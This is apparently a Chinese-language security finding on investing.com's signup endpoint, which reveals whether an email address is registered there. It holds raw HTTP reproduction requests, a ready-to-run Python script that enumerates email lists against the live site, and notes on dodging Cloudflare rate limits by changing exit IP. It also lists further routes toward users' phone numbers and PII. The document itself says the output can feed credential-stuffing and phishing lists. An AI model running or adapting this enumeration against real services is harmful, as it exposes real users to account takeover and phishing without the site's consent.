# investing.com 注册接口邮箱存在性枚举（signUpByEmail）

## 1. 结论

| 项 | 值 |
|---|---|
| 入口 | `POST https://www.investing.com/members-admin/auth/signUpByEmail` |
| 鉴权 | 无（不需要 Cookie / Token / CSRF token） |
| 验证码 | 无 |
| 产物 | 单个邮箱「已注册 / 未注册」布尔值（CWE-204 / CWE-200） |
| 严重度 | medium（不含 PII，可作为撞库/钓鱼名单输入） |

## 2. 判据表

| 邮箱状态 | HTTP | Content-Length | body |
|---|---|---|---|
| 已注册 | 200 | 81 | `{"response":"Invalid_Validation","msg":"This email already exists in our system"}` |
| 未注册（受理并进入邮箱验证） | 200 | ~2739 | `{"response":"Not_Verified_Email","is_incomplete_status":true,"popup":"<div id=\"emailConfirmationPopup\"...>"}` |
| 被限流 | 429 | — | Cloudflare Error 1015 `rate_limited`（`zone: www.investing.com`） |

## 3. 前置条件

1. 公网 HTTPS 可达 `www.investing.com`，Cloudflare 正常放行普通 POST。
2. 无需任何账号、Cookie、CSRF token。
3. 每个「未注册」结果会在目标站真实创建一个待验证账号，枚举前请规划好邮箱命名与台账。

## 4. 复现步骤

### 步骤 1 — 阳性基线（新邮箱被受理）

```http
POST /members-admin/auth/signUpByEmail HTTP/1.1
Host: www.investing.com
X-Requested-With: XMLHttpRequest
Origin: https://www.investing.com
Referer: https://www.investing.com/sign-up
Content-Type: multipart/form-data

user_email=invreg20261107a@example.com&password=Abc12345!
&user_firstname=Test&user_lastname=User
&broker_agree=0&ep_url=https://www.investing.com/sign-up
&user_agent=Mozilla/5.0
```

响应：

```http
HTTP/1.1 200 OK
Content-Type: text/html

{"response":"Not_Verified_Email","is_incomplete_status":true,"popup":"<div id=\"emailConfirmationPopup\"..."}
```

### 步骤 2 — 同一邮箱二次提交（oracle 成立）

同一条请求重放一次：

```http
HTTP/1.1 200 OK
Content-Length: 81

{"response":"Invalid_Validation","msg":"This email already exists in our system"}
```

### 步骤 3 — 阴性对照

把 `user_email` 换成另一个全新邮箱 → 仍返回 `Not_Verified_Email`。
证明差异唯一来源是「邮箱是否已注册」，不是输入差异、不是会话状态。

## 5. 批量脚本

```python
#!/usr/bin/env python3
# investing.com signUpByEmail 邮箱存在性枚举
# 用法: python investing_signup_email_enum.py emails.txt [--delay 5] [--proxy http://127.0.0.1:8788]
import argparse, json, sys, time
import requests

URL = "https://www.investing.com/members-admin/auth/signUpByEmail"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")
HEADERS = {
    "X-Requested-With": "XMLHttpRequest",
    "Origin": "https://www.investing.com",
    "Referer": "https://www.investing.com/sign-up",
    "User-Agent": UA,
}


def probe(sess, email, timeout=25):
    data = {
        "user_email": email,
        "password": "Abc12345!",          # 仅满足表单校验的占位口令
        "user_firstname": "Test",
        "user_lastname": "User",
        "broker_agree": "0",
        "ep_url": "https://www.investing.com/sign-up",
        "user_agent": UA,
    }
    r = sess.post(URL, headers=HEADERS, data=data, timeout=timeout, allow_redirects=False)
    body = r.text
    size = len(r.content)
    if r.status_code == 429 or "rate_limited" in body or "Error 1015" in body:
        return "RATE_LIMITED", r.status_code, size, body[:160]
    if r.status_code != 200:
        return "HTTP_%d" % r.status_code, r.status_code, size, body[:160]
    if "already exists in our system" in body:
        return "REGISTERED", r.status_code, size, body[:160]
    if "Not_Verified_Email" in body:
        return "NOT_REGISTERED", r.status_code, size, body[:160]
    return "UNKNOWN", r.status_code, size, body[:160]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("emails", help="每行一个邮箱，# 开头为注释")
    ap.add_argument("--delay", type=float, default=5.0, help="两条之间间隔秒数")
    ap.add_argument("--proxy", default=None, help="显式代理，如 http://127.0.0.1:8788")
    ap.add_argument("--out", default="enum_result.jsonl")
    a = ap.parse_args()

    sess = requests.Session()
    sess.trust_env = False               # 不继承系统全局代理；需要时显式 --proxy
    if a.proxy:
        sess.proxies = {"http": a.proxy, "https": a.proxy}

    emails = [l.strip() for l in open(a.emails, encoding="utf-8")
              if l.strip() and not l.strip().startswith("#")]

    with open(a.out, "a", encoding="utf-8") as fh:
        for e in emails:
            verdict, code, size, snip = probe(sess, e)
            print("%s\t%s\tHTTP=%s\tlen=%s" % (verdict, e, code, size))
            fh.write(json.dumps({"email": e, "verdict": verdict, "http": code,
                                 "len": size, "snip": snip}, ensure_ascii=False) + "\n")
            fh.flush()
            if verdict == "RATE_LIMITED":
                print("!! 触发 Cloudflare 1015，停止批量：换出口 IP 或等冷却", file=sys.stderr)
                break
            time.sleep(a.delay)


if __name__ == "__main__":
    main()
```

## 6. 失败/误判的常见原因（本目标实测）

1. **Cloudflare 1015 持续限流**：小写精确路径 `signUpByEmail` 在复测时对同一出口 IP 持续返回
   429（间隔 40s / 100s / 约 6 分钟单发仍 429）。这时拿不到 oracle，只能换出口或等冷却；
   把 429 当成"未注册"是最典型的误判。
2. **大小写路径变体不是 oracle**：`/SignUpByEmail`、`/signupByEmail` 返回 200 但恒为
   `{"response":"Invalid_Validation","msg":"This email already exists in our system"}`，
   对全新邮箱（含随机生成的）同样如此 —— 说明 CF 规则按小写路径精确匹配，源站路由回落到默认校验。
   别把这种 200 当阳性。
3. **以下变体不绕过限流**（实测仍 429）：尾斜杠 `/signUpByEmail/`、`?x=1`、
   URL 编码 `/signUpBy%45mail`、换 `m.investing.com` 或裸域 `investing.com` 同路径。
4. **AjaxSendResetPassword 无差分**：`POST /members-admin/auth/AjaxSendResetPassword/`
   对已注册与未注册邮箱一律返回 `{"response":false,"msg":"Wrong answer for image verification."}`
   （图形验证码前置），不能直接当 oracle。
5. **CheckPhone 未校准**：`POST /members-admin/auth/CheckPhone/`（`phone=` / `country=US`）
   对任意号码均返回纯文本 `success`，缺"已绑定号"阳性对照，故未能校准为手机号 oracle。
   短信验证弹窗 `/members-admin/service/getVerifyPhonePopup` 未登录返回 `_ERROR_SESSION_EXPIRED`，
   需先登录（且当时注册链被 429 阻断，未取得会话）。
6. **前端线索**：注册表单 JS（`main-<ver>.min.js`）确认提交到 `/members-admin/auth/signUpByEmail`，
   表单里含 `in_member_phone_phone` 字段，校验时同步调用 `CheckPhone`；内部错误字典明示存在
   `_phone_exists` 查重分支 —— 登录态下绑定手机号流程是手机号枚举的下一个候选 oracle。

## 7. 产出边界

- 只给出「该邮箱在本站是否注册」，不返回姓名、手机号、uid 等任何 PII。
- 通往「全站用户信息（含手机号码）」的后续链（注册 + 邮箱验证 → 手机号绑定 `_phone_exists`
  差分 → profile/settings IDOR）在本次时点均未走通，不要据此条目预期能直接拿到 PII。